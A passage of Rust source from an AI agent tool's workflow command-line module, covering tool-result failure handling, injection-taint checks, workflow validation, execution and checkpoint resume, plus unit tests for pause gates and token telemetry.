                    changed |= crate::safety::taint_airlock::record_visual_or_ui_tree_injection_taint_value(
                        &mut guard,
                        &tool_name,
                        val,
                    );
                }
                if changed {
                    crate::supervision::run_supervisor::record_current_subagent_taint(&guard);
                }
                guard.clone()
            };

            match result {
                Ok(value) => {
                    // A Rust Ok means "the tool returned a response", not "the
                    // requested operation succeeded". shell_exec encodes process
                    // failure in the payload (`{"exit_code": 7, …}`); other tools
                    // report `success: false`. Interpret both so a failed
                    // operation fails the workflow step (review finding: tool
                    // failures were reported as completed steps).
                    if let Some(code) = value.get("exit_code").and_then(|v| v.as_i64()) {
                        if code != 0 {
                            let stderr = value.get("stderr").and_then(|v| v.as_str()).unwrap_or("");
                            return Err(anyhow::anyhow!(
                                "tool '{tool_name}' exited with code {code}: {stderr}"
                            ));
                        }
                    }
                    if value.get("success").and_then(|v| v.as_bool()) == Some(false) {
                        let err = value
                            .get("error")
                            .and_then(|v| v.as_str())
                            .unwrap_or("unknown error");
                        return Err(anyhow::anyhow!("tool '{tool_name}' failed: {err}"));
                    }
                    if value.get("passed").and_then(|v| v.as_bool()) == Some(false) {
                        let detail = value
                            .get("error")
                            .and_then(|v| v.as_str())
                            .or_else(|| value.get("reason").and_then(|v| v.as_str()))
                            .or_else(|| value.get("detail").and_then(|v| v.as_str()))
                            .map(str::to_string)
                            .unwrap_or_else(|| {
                                if let (Some(sim), Some(thresh)) = (
                                    value.get("pixel_similarity").and_then(|v| v.as_f64()),
                                    value.get("threshold").and_then(|v| v.as_f64()),
                                ) {
                                    format!("pixel_similarity {sim} < threshold {thresh}")
                                } else {
                                    "verification check returned passed=false".to_string()
                                }
                            });
                        return Err(anyhow::anyhow!(
                            "tool '{tool_name}' check did not pass: {detail}"
                        ));
                    }
                    if value.get("ok").and_then(|v| v.as_bool()) == Some(false) {
                        let detail = value
                            .get("error")
                            .and_then(|v| v.as_str())
                            .or_else(|| value.get("detail").and_then(|v| v.as_str()))
                            .unwrap_or("operation returned ok=false");
                        return Err(anyhow::anyhow!("tool '{tool_name}' failed: {detail}"));
                    }
                    if value.get("timed_out").and_then(|v| v.as_bool()) == Some(true) {
                        return Err(anyhow::anyhow!("tool '{tool_name}' timed out"));
                    }
                    if !crate::safety::taint_airlock::tool_result_carries_read_content(
                        &tool_name, &value,
                    ) && !crate::agent::tool_dispatch::tool_result_value_indicates_success(
                        &value,
                    ) {
                        let detail = value
                            .get("error")
                            .and_then(|v| v.as_str())
                            .unwrap_or("tool payload reported failure");
                        return Err(anyhow::anyhow!("tool '{tool_name}' failed: {detail}"));
                    }
                    let raw_str = value.to_string();
                    if active_taint.is_tainted()
                        && !crate::config::is_local_endpoint(&policy_config.endpoint)
                        && crate::safety::taint_airlock::payload_contains_inline_image(&raw_str)
                    {
                        let refusal =
                            crate::safety::taint_airlock::format_inline_image_airlock_refusal(
                                &active_taint,
                                &tool_name,
                            );
                        return Err(crate::errors::SafetyError::BlockedCommand {
                            command: tool_name,
                            reason: refusal,
                        }
                        .into());
                    }
                    let sanitized = crate::safety::source_context::sanitize_tool_context(
                        &tool_name,
                        &call.function.arguments,
                        &raw_str,
                        true,
                    )
                    .content;
                    Ok(sanitized)
                }
                Err(err) => {
                    tracing::warn!(tool = %tool_name, error = %err, "workflow tool execution failed");
                    Err(err)
                }
            }
        })
    })
}

#[cfg_attr(not(test), allow(dead_code))]
pub(crate) fn default_workflow_name(path: &std::path::Path) -> String {
    match path.file_stem().and_then(|s| s.to_str()) {
        Some(name) => name.to_string(),
        None => {
            warn!(
                "Could not infer workflow name from file '{}'; using '{}'",
                path.display(),
                DEFAULT_WORKFLOW_NAME
            );
            DEFAULT_WORKFLOW_NAME.to_string()
        }
    }
}

/// Directory whose YAML workflows are loaded next to `path`. A bare file
/// name has the EMPTY parent `""`, which walkdir cannot open ("IO error for
/// operation on : No such file or directory" for `workflow run wf.yaml`);
/// that means the current directory.
pub(crate) fn related_workflow_dir(path: &std::path::Path) -> &std::path::Path {
    path.parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        .unwrap_or_else(|| std::path::Path::new("."))
}

pub(crate) fn load_related_yaml_workflows(
    executor: &mut WorkflowExecutor,
    path: &std::path::Path,
) -> Result<()> {
    // Always load the target workflow strictly so invalid target YAML fails clearly.
    executor.load_file(path)?;
    let target_canon = std::fs::canonicalize(path).ok();

    for entry in walkdir::WalkDir::new(related_workflow_dir(path)).max_depth(1) {
        let entry = entry?;
        if !entry.file_type().is_file() {
            continue;
        }

        let workflow_path = entry.path();
        if let Some(ref target) = target_canon {
            if std::fs::canonicalize(workflow_path).ok().as_ref() == Some(target) {
                continue;
            }
        } else if workflow_path == path {
            continue;
        }

        if workflow_file_kind(workflow_path) == Some(WorkflowFileKind::Yaml) {
            if let Err(err) = executor.load_file(workflow_path) {
                tracing::debug!(
                    path = %workflow_path.display(),
                    error = %err,
                    "Skipping non-workflow or unrelated YAML file in workflow directory"
                );
            }
        }
    }

    Ok(())
}

pub(crate) async fn handle_workflow_command(
    command: WorkflowCommands,
    config: &Config,
    ctx: &WorkshopContext,
    quiet: bool,
) -> Result<()> {
    use crate::swl::{check_codegen_compatibility, lower_document, parse_document};

    if !quiet {
        println!("{}", render_header(ctx));
    }

    match command {
        WorkflowCommands::Validate { file } => {
            let path = std::path::Path::new(&file);
            if !path.exists() {
                anyhow::bail!("Workflow file not found: {}", file);
            }

            match workflow_file_kind(path) {
                Some(WorkflowFileKind::Swl) => {
                    println!(
                        "\n{} {}\n",
                        Glyphs::gear(),
                        "SWL Validation".workshop_title()
                    );
                    println!(
                        "   {} File: {}",
                        Glyphs::journal(),
                        file.as_str().path_local()
                    );

                    let source = super::subcommands::read_bounded_cli_file(
                        path,
                        4 * 1024 * 1024,
                        "SWL workflow file",
                    )?;
                    let doc = match parse_document(&source) {
                        Ok(d) => d,
                        Err(e) => {
                            println!("\n   {} Validation failed:\n", Glyphs::frost());
                            println!("   {}\n", e);
                            anyhow::bail!("SWL validation failed");
                        }
                    };

                    let lowered = lower_document(&doc)?;
                    let type_issues = check_codegen_compatibility(&doc);
                    if type_issues.is_empty() {
                        println!("\n   {} SWL file is valid!", Glyphs::bloom());
                        println!("   Name: {}", doc.name.emphasis());
                        println!("   Version: {}", doc.version);
                        println!(
                            "   Agents: {}",
                            doc.agents.len().to_string().garden_healthy()
                        );
                        println!(
                            "   Workflows: {}",
                            doc.workflows.len().to_string().garden_healthy()
                        );
                        if !lowered.warnings.is_empty() {
                            println!("   {} Lowering warnings:", Glyphs::fallen_leaf());
                            for warning in &lowered.warnings {
                                println!("      - {}", warning);
                            }
                        }
                        println!();
                    } else {
                        println!(
                            "\n   {} Codegen compatibility issues found:\n",
                            Glyphs::frost()
                        );
                        for issue in &type_issues {
                            println!(
                                "   - {}: {}",
                                issue.path.clone().path_local(),
                                issue.message
                            );
                        }
                        println!();
                        anyhow::bail!(
                            "SWL validation failed with {} codegen compatibility issues",
                            type_issues.len()
                        );
                    }
                }
                Some(WorkflowFileKind::Yaml) => {
                    println!(
                        "\n{} {}\n",
                        Glyphs::gear(),
                        "YAML Workflow Validation".workshop_title()
                    );
                    println!(
                        "   {} File: {}",
                        Glyphs::journal(),
                        file.as_str().path_local()
                    );

                    let source = super::subcommands::read_bounded_cli_file(
                        path,
                        4 * 1024 * 1024,
                        "YAML workflow file",
                    )?;
                    let workflow: crate::workflows::Workflow = serde_yaml::from_str(&source)
                        .map_err(|e| anyhow::anyhow!("Failed to parse workflow YAML: {}", e))?;

                    let mut executor = WorkflowExecutor::new_with_config(&config.safety);
                    load_related_yaml_workflows(&mut executor, path)?;
                    let issues = executor.validate_loaded_workflow(&workflow.name);
                    if !issues.is_empty() {
                        println!("\n   {} Validation issues found:\n", Glyphs::frost());
                        for issue in &issues {
                            println!("   - {}", issue);
                        }
                        println!();
                        anyhow::bail!(
                            "YAML workflow validation failed with {} issue(s)",
                            issues.len()
                        );
                    }

                    println!("\n   {} YAML workflow is valid!", Glyphs::bloom());
                    println!("   Name: {}", workflow.name.emphasis());
                    println!("   Version: {}", workflow.version);
                    println!(
                        "   Steps: {}",
                        workflow.steps.len().to_string().garden_healthy()
                    );
                    println!(
                        "   Inputs: {}",
                        workflow.inputs.len().to_string().garden_healthy()
                    );
                    println!();
                }
                None => anyhow::bail!(
                    "Unsupported workflow file '{}'. Use .swl, .yaml, or .yml",
                    file
                ),
            }
        }

        WorkflowCommands::Codegen { file } => {
            if !file.exists() {
                anyhow::bail!("Workflow file not found: {}", file.display());
            }
            if workflow_file_kind(&file) != Some(WorkflowFileKind::Swl) {
                anyhow::bail!(
                    "Codegen only supports .swl files (got '{}')",
                    file.display()
                );
            }

            let source = super::subcommands::read_bounded_cli_file(
                &file,
                4 * 1024 * 1024,
                "SWL workflow file",
            )?;
            let doc = match parse_document(&source) {
                Ok(d) => d,
                Err(e) => {
                    anyhow::bail!("Failed to parse SWL file {}: {}", file.display(), e);
                }
            };
            let type_issues = check_codegen_compatibility(&doc);
            if !type_issues.is_empty() {
                let details = type_issues
                    .iter()
                    .map(|issue| format!("- {}: {}", issue.path, issue.message))
                    .collect::<Vec<_>>()
                    .join("\n");
                anyhow::bail!("SWL codegen compatibility check failed:\n{}", details);
            }

            print!("{}", crate::swl::codegen::generate_rust_stub(&doc));
        }

        WorkflowCommands::Run {
            file,
            workflow,
            input,
            dry_run,
            resume,
        } => {
            let path = std::path::Path::new(&file);
            // Live runs are checkpointed per step so a failed or
            // budget-stopped run can be resumed (`--resume`).
            let checkpoint_store =
                crate::workflows::CheckpointStore::for_workspace(&std::env::current_dir()?);
            let resumed_run = resume
                .as_deref()
                .map(|run_id| {
                    crate::workflows::WorkflowRun::resume(checkpoint_store.clone(), run_id)
                })
                .transpose()?;
            if !path.exists() {
                anyhow::bail!("Workflow file not found: {}", file);
            }

            let inputs = parse_workflow_inputs(&input)?;

            match workflow_file_kind(path) {
                Some(WorkflowFileKind::Swl) => {
                    use crate::swl::{lower_document, parse_document};

                    let source = super::subcommands::read_bounded_cli_file(
                        path,
                        4 * 1024 * 1024,
                        "SWL workflow file",
                    )?;
                    let doc = match parse_document(&source) {
                        Ok(d) => d,
                        Err(e) => {
                            anyhow::bail!("Failed to parse SWL file: {}", e);
                        }
                    };

                    let lowered = lower_document(&doc)?;
                    let declared_order = crate::swl::extract_workflow_order(&source);
                    let workflow_name = workflow
                        .clone()
                        .or_else(|| {
                            resumed_run
                                .as_ref()
                                .and_then(|run| run.resumed_workflow_name())
                                .map(str::to_string)
                        })
                        .or_else(|| {
                            declared_order
                                .into_iter()
                                .find(|name| doc.workflows.contains_key(name))
                        })
                        .or_else(|| lowered.workflows.first().map(|w| w.name.clone()))
                        .or_else(|| doc.workflows.keys().next().cloned())
                        .unwrap_or_else(|| "main".to_string());

                    if !doc.workflows.contains_key(&workflow_name) {
                        anyhow::bail!(
                            "Workflow '{}' not found in '{}' (available: {})",
                            workflow_name,
                            file,
                            doc.workflows.keys().cloned().collect::<Vec<_>>().join(", ")
                        );
                    }

                    if dry_run {
                        println!(
                            "\n{} {} (dry-run mode)\n",
                            Glyphs::gear(),
                            "SWL Workflow".workshop_title()
                        );
                        println!(
                            "   {} File: {}",
                            Glyphs::journal(),
                            file.as_str().path_local()
                        );
                        if !inputs.is_empty() {
                            println!("   {} Inputs: {:?}", Glyphs::journal(), inputs);
                        }
                        if !lowered.warnings.is_empty() {
                            println!("   {} Lowering warnings:", Glyphs::fallen_leaf());
                            for warning in &lowered.warnings {
                                println!("      - {}", warning);
                            }
                        }
                        println!();

                        let mut executor =
                            WorkflowExecutor::new_dry_run_with_config(&config.safety)
                                .with_step_timeout_secs(config.agent.step_timeout_secs);
                        lowered.register_into(&mut executor);
                        let swl_validation_issues =
                            executor.validate_loaded_workflow(&workflow_name);
                        if !swl_validation_issues.is_empty() {
                            anyhow::bail!(
                                "SWL workflow '{}' failed structural validation with {} issue(s): {}",
                                workflow_name,
                                swl_validation_issues.len(),
                                swl_validation_issues.join("; ")
                            );
                        }

                        let working_dir = std::env::current_dir()?;
                        let result = executor
                            .execute(&workflow_name, inputs, working_dir)
                            .await?;
                        if result.status == crate::orchestration::workflows::WorkflowStatus::DryRun
                            && result.failed_steps().is_empty()
                            && result.stop_reason.is_none()
                        {
                            println!(
                                "   {} {}",
                                Glyphs::leaf(),
                                workflow_completion_line(&result)
                            );
                        } else if result.status
                            == crate::orchestration::workflows::WorkflowStatus::Failed
                            || !result.failed_steps().is_empty()
                            || result.stop_reason.is_some()
                        {
                            println!(
                                "   {} Workflow failed (dry-run) after {}ms",
                                Glyphs::fallen_leaf(),
                                result.duration_ms
                            );
                            for failed in result.failed_steps() {
                                if let Some(err) = &failed.error {
                                    println!(
                                        "   {} Step '{}' failed: {}",
                                        Glyphs::fallen_leaf(),
                                        failed.step_id,
                                        err
                                    );
                                }
                            }
                            if let Some(reason) = &result.stop_reason {
                                println!("   {} Stopped: {}", Glyphs::fallen_leaf(), reason);
                            }
                        } else if result.status
                            == crate::orchestration::workflows::WorkflowStatus::CompletedWithSkips
                        {
                            println!(
                                "   {} {}",
                                Glyphs::fallen_leaf(),
                                workflow_completion_line(&result)
                            );
                        }
                        if !result.outputs.is_empty() {
                            println!("   {} Outputs:", Glyphs::journal());
                            for (name, value) in &result.outputs {
                                println!("      {} = {:?}", name.as_str().emphasis(), value);
                            }
                        }
                        println!();
                        let _ = verify_swl_dry_run_completion(&workflow_name, &result)?;
                    } else {
                        println!("\n{} {}\n", Glyphs::gear(), "SWL Workflow".workshop_title());
                        println!(
                            "   {} File: {}",
                            Glyphs::journal(),
                            file.as_str().path_local()
                        );
                        if !inputs.is_empty() {
                            println!("   {} Inputs: {:?}", Glyphs::journal(), inputs);
                        }
                        if !lowered.warnings.is_empty() {
                            println!("   {} Lowering warnings:", Glyphs::fallen_leaf());
                            for warning in &lowered.warnings {
                                println!("      - {}", warning);
                            }
                        }
                        println!();

                        let tool_guardrails = lowered.tool_guardrails.clone();
                        let step_tool_guardrails = lowered.step_tool_guardrails.clone();
                        let mut executor = attach_cli_workflow_pause_handler(
                            WorkflowExecutor::new_with_config(&config.safety)
                                .with_step_timeout_secs(config.agent.step_timeout_secs),
                            config.execution_mode,
                            quiet,
                        );
                        lowered.register_into(&mut executor);
                        let swl_validation_issues =
                            executor.validate_loaded_workflow(&workflow_name);
                        if !swl_validation_issues.is_empty() {
                            anyhow::bail!(
                                "SWL workflow '{}' failed structural validation with {} issue(s): {}",
                                workflow_name,
                                swl_validation_issues.len(),
                                swl_validation_issues.join("; ")
                            );
                        }

                        let client = std::sync::Arc::new(crate::api::ApiClient::new(config)?);
                        let shared_policy = WorkflowToolPolicyState::from_config(config);
                        if let Some(cp) = resumed_run.as_ref().and_then(|r| r.resume_from.as_ref())
                        {
                            shared_policy.merge_checkpoint_taint(&cp.session_taint);
                        }
                        executor = executor
                            .with_session_taint(std::sync::Arc::clone(&shared_policy.session_taint))
                            .with_async_llm_handler(build_workflow_llm_handler_with_policy(
                                client,
                                config.model.clone(),
                                &config.safety,
                                tool_guardrails,
                                step_tool_guardrails,
                                shared_policy.clone(),
                            ))
                            .with_tool_handler(build_workflow_tool_handler_with_policy(
                                config,
                                shared_policy,
                            ));

                        println!(
                            "   {} Executing workflow: {}\n",
                            Glyphs::compass(),
                            workflow_name.as_str().emphasis()
                        );

                        let working_dir = std::env::current_dir()?;
                        let run = resumed_run.clone().unwrap_or_else(|| {
                            crate::workflows::WorkflowRun::fresh(
                                checkpoint_store.clone(),
                                &workflow_name,
                            )
                        });
                        print_workflow_run_id(&run);
                        let result = executor
                            .execute_run(&workflow_name, inputs, working_dir, run)
                            .await?;

                        if !result.failed_steps().is_empty()
                            || result.status == crate::workflows::WorkflowStatus::Failed
                            || result.stop_reason.is_some()
                        {
                            println!(
                                "\n   {} {}",
                                Glyphs::fallen_leaf(),
                                workflow_completion_line(&result)
                            );
                            for failed in result.failed_steps() {
                                if let Some(err) = &failed.error {
                                    println!(
                                        "   {} Step '{}' failed: {}",
                                        Glyphs::fallen_leaf(),
                                        failed.step_id,
                                        err
                                    );
                                }
                            }
                            if let Some(reason) = &result.stop_reason {
                                println!("   {} Stopped: {}", Glyphs::fallen_leaf(), reason);
                            }
                            print_workflow_resume_hint(&result, &file);
                        } else {
                            match result.status {
                                crate::workflows::WorkflowStatus::Completed => {
                                    println!(
                                        "\n   {} {}",
                                        Glyphs::flower(),
                                        workflow_completion_line(&result)
                                    );
                                }
                                crate::workflows::WorkflowStatus::CompletedWithSkips => {
                                    println!(
                                        "\n   {} {}",
                                        Glyphs::fallen_leaf(),
                                        workflow_completion_line(&result)
                                    );
                                }
                                crate::workflows::WorkflowStatus::DryRun => {
                                    println!(
                                        "\n   {} {}",
                                        Glyphs::leaf(),
                                        workflow_completion_line(&result)
                                    );
                                }
                                other => {
                                    println!(
                                        "\n   {} Workflow ended with status: {:?}",
                                        Glyphs::leaf(),
                                        other
                                    );
                                    if matches!(
                                        other,
                                        crate::workflows::WorkflowStatus::Paused
                                            | crate::workflows::WorkflowStatus::Cancelled
                                    ) {
                                        print_workflow_resume_hint(&result, &file);
                                    }
                                }
                            }
                        }

                        print_workflow_telemetry(&result);
                        if !result.outputs.is_empty() {
                            println!("\n   {} Outputs:", Glyphs::journal());
                            for (name, value) in &result.outputs {
                                println!("      {} = {:?}", name.as_str().emphasis(), value);
                            }
                        }
                        println!();

                        // Live runs exit zero on Completed or CompletedWithSkips (with
                        // skipped counts surfaced honestly in workflow_completion_line),
                        // and fail closed on Failed, DryRun, Paused, Cancelled, or any
                        // budget/guardrail stop_reason (AGENTS.md §3).
                        verify_live_workflow_completion(&workflow_name, &result)?;
                    }
                }
                Some(WorkflowFileKind::Yaml) => {
                    let source = super::subcommands::read_bounded_cli_file(
                        path,
                        4 * 1024 * 1024,
                        "YAML workflow file",
                    )?;
                    let parsed_workflow: crate::workflows::Workflow = serde_yaml::from_str(&source)
                        .map_err(|e| {
                            anyhow::anyhow!("Failed to parse workflow YAML '{}': {}", file, e)
                        })?;
                    if let Some(requested) = workflow.as_deref() {
                        if requested != parsed_workflow.name {
                            anyhow::bail!(
                                "Requested workflow '{}' does not match workflow '{}' in '{}'",
                                requested,
                                parsed_workflow.name,
                                file
                            );
                        }
                    }
                    let workflow_name = parsed_workflow.name;

                    let mut executor = if dry_run {
                        println!(
                            "\n{} {} (dry-run mode)\n",
                            Glyphs::gear(),
                            "YAML Workflow".workshop_title()
                        );
                        WorkflowExecutor::new_dry_run_with_config(&config.safety)
                            .with_step_timeout_secs(config.agent.step_timeout_secs)
                    } else {
                        println!(
                            "\n{} {}\n",
                            Glyphs::gear(),
                            "YAML Workflow".workshop_title()
                        );
                        attach_cli_workflow_pause_handler(
                            WorkflowExecutor::new_with_config(&config.safety)
                                .with_step_timeout_secs(config.agent.step_timeout_secs),
                            config.execution_mode,
                            quiet,
                        )
                    };

                    load_related_yaml_workflows(&mut executor, path)?;
                    let validation_issues = executor.validate_loaded_workflow(&workflow_name);
                    if !validation_issues.is_empty() {
                        println!("\n   {} Validation issues found:\n", Glyphs::frost());
                        for issue in &validation_issues {
                            println!("   - {}", issue);
                        }
                        println!();
                        anyhow::bail!(
                            "YAML workflow validation failed with {} issue(s)",
                            validation_issues.len()
                        );
                    }

                    if !dry_run {
                        let client = std::sync::Arc::new(crate::api::ApiClient::new(config)?);
                        let shared_policy = WorkflowToolPolicyState::from_config(config);
                        if let Some(cp) = resumed_run.as_ref().and_then(|r| r.resume_from.as_ref())
                        {
                            shared_policy.merge_checkpoint_taint(&cp.session_taint);
                        }
                        executor = executor
                            .with_session_taint(std::sync::Arc::clone(&shared_policy.session_taint))
                            .with_async_llm_handler(build_workflow_llm_handler_with_policy(
                                client,
                                config.model.clone(),
                                &config.safety,
                                Vec::new(),
                                std::collections::HashMap::new(),
                                shared_policy.clone(),
                            ))
                            .with_tool_handler(build_workflow_tool_handler_with_policy(
                                config,
                                shared_policy,
                            ));
                    }

                    println!(
                        "   {} File: {}",
                        Glyphs::journal(),
                        file.as_str().path_local()
                    );
                    println!(
                        "   {} Running workflow: {}",
                        Glyphs::compass(),
                        workflow_name.clone().emphasis()
                    );
                    if !inputs.is_empty() {
                        println!("   {} Inputs: {:?}", Glyphs::journal(), inputs);
                    }
                    println!();

                    let working_dir = std::env::current_dir()?;
                    let result = if dry_run {
                        executor
                            .execute(&workflow_name, inputs, working_dir)
                            .await?
                    } else {
                        let run = resumed_run.clone().unwrap_or_else(|| {
                            crate::workflows::WorkflowRun::fresh(
                                checkpoint_store.clone(),
                                &workflow_name,
                            )
                        });
                        print_workflow_run_id(&run);
                        executor
                            .execute_run(&workflow_name, inputs, working_dir, run)
                            .await?
                    };

                    if !result.failed_steps().is_empty()
                        || result.status == crate::workflows::WorkflowStatus::Failed
                        || result.stop_reason.is_some()
                    {
                        if dry_run {
                            println!(
                                "\n   {} Workflow failed (dry-run) after {}ms",
                                Glyphs::fallen_leaf(),
                                result.duration_ms
                            );
                        } else {
                            println!(
                                "\n   {} {}",
                                Glyphs::fallen_leaf(),
                                workflow_completion_line(&result)
                            );
                        }
                        for failed in result.failed_steps() {
                            if let Some(err) = &failed.error {
                                println!(
                                    "   {} Step '{}' failed: {}",
                                    Glyphs::fallen_leaf(),
                                    failed.step_id,
                                    err
                                );
                            }
                        }
                        if let Some(reason) = &result.stop_reason {
                            println!("   {} Stopped: {}", Glyphs::fallen_leaf(), reason);
                        }
                        if !dry_run {
                            print_workflow_resume_hint(&result, &file);
                        }
                    } else {
                        match result.status {
                            crate::workflows::WorkflowStatus::Completed => {
                                println!(
                                    "\n   {} {}",
                                    Glyphs::flower(),
                                    workflow_completion_line(&result)
                                );
                            }
                            crate::workflows::WorkflowStatus::CompletedWithSkips => {
                                println!(
                                    "\n   {} {}",
                                    Glyphs::fallen_leaf(),
                                    workflow_completion_line(&result)
                                );
                            }
                            crate::workflows::WorkflowStatus::DryRun => {
                                println!(
                                    "\n   {} {}",
                                    Glyphs::leaf(),
                                    workflow_completion_line(&result)
                                );
                            }
                            other => {
                                println!(
                                    "\n   {} Workflow ended with status: {:?}",
                                    Glyphs::leaf(),
                                    other
                                );
                                if !dry_run
                                    && matches!(
                                        other,
                                        crate::workflows::WorkflowStatus::Paused
                                            | crate::workflows::WorkflowStatus::Cancelled
                                    )
                                {
                                    print_workflow_resume_hint(&result, &file);
                                }
                            }
                        }
                    }

                    print_workflow_telemetry(&result);
                    if !result.outputs.is_empty() {
                        println!("\n   {} Outputs:", Glyphs::journal());
                        for (name, value) in &result.outputs {
                            println!("      {} = {:?}", name.as_str().emphasis(), value);
                        }
                    }
                    println!();

                    // Same contract as the SWL path: dry-run accepts clean DryRun
                    // previews (no failed steps, no stop_reason); live runs accept
                    // Completed or CompletedWithSkips with no stop_reason (AGENTS.md §3).
                    if dry_run {
                        let _ =
                            verify_workflow_dry_run_completion("YAML", &workflow_name, &result)?;
                    } else {
                        verify_live_workflow_completion(&workflow_name, &result)?;
                    }
                }
                None => anyhow::bail!(
                    "Unsupported workflow file '{}'. Use .swl, .yaml, or .yml",
                    file
                ),
            }
        }

        WorkflowCommands::List { dir, all } => {
            println!(
                "\n{} {}\n",
                Glyphs::gear(),
                "Available Workflows".workshop_title()
            );

            let dir_path = std::path::Path::new(&dir);
            if !dir_path.exists() {
                anyhow::bail!("Directory not found: {}", dir);
            }

            // Find SWL files
            let mut swl_files = Vec::new();
            let mut yaml_files = Vec::new();

            for entry in walkdir::WalkDir::new(dir_path).max_depth(2) {
                let entry = entry?;
                if entry.file_type().is_file() {
                    let path = entry.path();
                    if let Some(ext) = path.extension() {
                        if ext == "swl" {
                            swl_files.push(path.to_path_buf());
                        } else if all && (ext == "yaml" || ext == "yml") {
                            // Try to parse strictly as a Selfware YAML workflow file
                            if let Ok(content) = super::subcommands::read_bounded_cli_file(
                                path,
                                4 * 1024 * 1024,
                                "YAML workflow file",
                            ) {
                                if serde_yaml::from_str::<crate::workflows::Workflow>(&content)
                                    .is_ok()
                                {
                                    yaml_files.push(path.to_path_buf());
                                }
                            }
                        }
                    }
                }
            }

            if swl_files.is_empty() && yaml_files.is_empty() {
                println!("   No workflow files found.\n");
                println!(
                    "   {} Tip: Create .swl files to define workflows\n",
                    Glyphs::sprout()
                );
            } else {
                if !swl_files.is_empty() {
                    println!("   {} SWL Workflows:", Glyphs::journal());
                    for file in &swl_files {
                        let name = file
                            .file_stem()
                            .and_then(|s| s.to_str())
                            .unwrap_or("unknown");
                        let rel_path = file.strip_prefix(dir_path).unwrap_or(file.as_path());
                        println!(
                            "      {} {} ({})",
                            Glyphs::flower(),
                            name.to_string().emphasis(),
                            rel_path.display()
                        );
                    }
                    println!();
                }

                if all && !yaml_files.is_empty() {
                    println!("   {} YAML Workflows:", Glyphs::journal());
                    for file in &yaml_files {
                        let name = file
                            .file_stem()
                            .and_then(|s| s.to_str())
                            .unwrap_or("unknown");
                        let rel_path = file.strip_prefix(dir_path).unwrap_or(file.as_path());
                        println!("      {} {} ({})", Glyphs::leaf(), name, rel_path.display());
                    }
                    println!();
                }

                println!(
                    "   Found {} workflow file(s)\n",
                    (swl_files.len() + yaml_files.len())
                        .to_string()
                        .garden_healthy()
                );
            }
        }
    }

    Ok(())
}

#[cfg(test)]
mod autonomous_pause_tests {
    use super::*;
    use crate::config::ExecutionMode;
    use crate::workflows::{Workflow, WorkflowStatus};
    use std::collections::HashMap;

    fn sample_pause_workflow() -> Workflow {
        serde_yaml::from_str(
            r#"
name: pause_gate
description: Pause gate test
steps:
  - id: gate
    name: Approval gate
    type: pause
    message: Proceed with autonomous deployment?
"#,
        )
        .expect("parse pause_gate workflow")
    }

    #[tokio::test]
    async fn yolo_and_daemon_auto_confirm_workflow_pause_steps_without_blocking() {
        let dir = tempfile::tempdir().unwrap();
        for mode in [ExecutionMode::Yolo, ExecutionMode::Daemon] {
            let mut exec = attach_cli_workflow_pause_handler_with_tty(
                WorkflowExecutor::new_with_config(&SafetyConfig::default()),
                mode,
                true, // even when stdin IS a TTY, autonomous mode must not block on stdin!
                true,
            );
            exec.register(sample_pause_workflow());
            let res = exec
                .execute("pause_gate", HashMap::new(), dir.path().to_path_buf())
                .await
                .expect("execute workflow");
            assert_eq!(
                res.status,
                WorkflowStatus::Completed,
                "{mode:?} must auto-confirm workflow pause steps without blocking"
            );
            assert!(
                matches!(
                    res.step_results.get("gate").and_then(|s| s.output.as_ref()),
                    Some(VarValue::String(v)) if v == "confirmed"
                ),
                "expected confirmed pause output, got: {:?}",
                res.step_results.get("gate")
            );
        }
    }

    #[tokio::test]
    async fn headless_normal_mode_keeps_workflow_pause_fail_closed() {
        let dir = tempfile::tempdir().unwrap();
        let mut exec = attach_cli_workflow_pause_handler_with_tty(
            WorkflowExecutor::new_with_config(&SafetyConfig::default()),
            ExecutionMode::Normal,
            false, // non-TTY headless normal mode
            true,
        );
        exec.register(sample_pause_workflow());
        let res = exec
            .execute("pause_gate", HashMap::new(), dir.path().to_path_buf())
            .await
            .expect("execute workflow");
        assert_eq!(
            res.status,
            WorkflowStatus::Failed,
            "headless Normal mode must fail closed on StepType::Pause"
        );
    }

    #[test]
    fn workflow_llm_output_from_response_treats_all_zero_usage_as_unmetered() {
        let zero_resp = crate::api::ChatResponse {
            model: "mock-model".to_string(),
            choices: vec![crate::api::types::Choice {
                index: 0,
                message: crate::api::types::Message::assistant("hello"),
                reasoning_content: None,
                finish_reason: Some("stop".to_string()),
                logprobs: None,
            }],
            usage: crate::api::types::Usage::default(),
            ..Default::default()
        };
        let zero_out = workflow_llm_output_from_response(zero_resp).expect("zero usage output");
        assert!(
            zero_out.usage.is_none(),
            "all-zero provider usage must stay None so WorkflowExecutor counts it as unmetered"
        );

        let mut metered_resp = crate::api::ChatResponse {
            model: "mock-model".to_string(),
            choices: vec![crate::api::types::Choice {
                index: 0,
                message: crate::api::types::Message::assistant("hello"),
                reasoning_content: None,
                finish_reason: Some("stop".to_string()),
                logprobs: None,
            }],
            ..Default::default()
        };
        metered_resp.usage.prompt_tokens = 12;
        metered_resp.usage.completion_tokens = 8;
        metered_resp.usage.total_tokens = 20;
        let metered_out =
            workflow_llm_output_from_response(metered_resp).expect("metered usage output");
        assert_eq!(
            metered_out.usage,
            Some(LlmTokenUsage {
                prompt_tokens: 12,
                completion_tokens: 8,
                total_tokens: 20,
            })
        );
    }

    #[test]
    fn workflow_tokens_line_names_unmetered_and_partial_token_telemetry() {
        let unmetered = crate::workflows::WorkflowTelemetry {
            llm_calls: 2,
            unmetered_llm_calls: 2,
            ..Default::default()
        };
        let line = workflow_tokens_line(&unmetered);
        assert!(
            line.contains("not tracked") && line.contains("2 LLM call(s)"),
            "{line}"
        );

        let partial = crate::workflows::WorkflowTelemetry {
            llm_calls: 2,
            prompt_tokens: 30,
            completion_tokens: 20,
            total_tokens: 0,
            unmetered_llm_calls: 1,
            ..Default::default()
        };
        let partial_line = workflow_tokens_line(&partial);
        assert!(
            partial_line.contains("50 known total")
                && partial_line.contains("incomplete")
                && !partial_line.contains("reported no token usage"),
            "{partial_line}"
        );

        let complete = crate::workflows::WorkflowTelemetry {
            llm_calls: 1,
            prompt_tokens: 30,
            completion_tokens: 20,
            total_tokens: 50,
            unmetered_llm_calls: 0,
            ..Default::default()
        };
        assert_eq!(
            workflow_tokens_line(&complete),
            "Tokens: 30 in / 20 out / 50 total"
        );
    }

    #[test]
    fn workflow_completion_line_qualifies_unverified_token_accounting() {
        let mut res = crate::workflows::WorkflowResult {
            workflow_name: "wf".to_string(),
            run_id: None,
            status: WorkflowStatus::Completed,
            step_results: HashMap::new(),
            outputs: HashMap::new(),
            duration_ms: 420,
            logs: std::collections::VecDeque::new(),
            telemetry: crate::workflows::WorkflowTelemetry {
